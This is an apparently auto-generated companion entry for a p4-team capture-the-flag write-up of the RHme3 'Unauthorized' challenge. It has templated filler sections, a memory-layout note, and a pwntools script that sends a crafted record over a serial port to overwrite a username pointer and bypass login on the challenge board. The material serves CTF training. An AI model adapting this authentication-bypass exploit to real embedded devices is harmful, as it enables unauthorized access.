# Unauthorized, Exp, 100pts

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1938136C612E9BCF`
> Repository: p4-team/ctf
> Original path: 2018-04-30-rhme3/unauthorized.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-04-30-rhme3/unauthorized.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018 04 30 Rhme 3
**Difficulty:** 

## Description

Public 2018 04 30 rhme 3 write-up for Unauthorized, Exp, 100pts.

## Concept

Public 2018 04 30 rhme 3 write-up for Unauthorized, Exp, 100pts.

## Objective

Reproduce the documented solution for Unauthorized, Exp, 100pts and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
structure at 0x3001
sha256(password) - 0x20 bytes
address(username) - 2 bytes
size(username) + 1 - 2 bytes
username

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
#!/usr/bin/python2

from pwn import *

def attack(connection):
    def send(bytes):
        for byte in bytes:
            connection.send(byte)
            connection.recvuntil(byte)

    user = "p4"
    password = "P4 8 11 |~gg~|`jjnb"

    connection.recvuntil("Initialized      \r\n")

    buffer = StringIO()
    buffer.write("{:d}:".format(0x0eac))
    buffer.write("10:")
    buffer.write(hashlib.sha256(password).digest())
    buffer.write(p16(0x3025))
    buffer.write(p16(len(user) + 1))
    buffer.write(user)
    buffer.write("\x00")
    data = buffer.getvalue()
    if "\n" in data:
        raise Exception
    send("{:s}\n".format(data))

    connection.recvuntil("Unknown user!")

    send("{:d}:{:d}:{:s}{:s}\n".format(len(user), len(password), user, password))

    connection.recvuntil("FIXME")

context.log_level = "debug"
with serialtube(port = "/dev/ttyUSB0", baudrate = 115200) as connection:
    attack(connection)
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-04-30-rhme3/unauthorized.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-04-30-rhme3/unauthorized.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
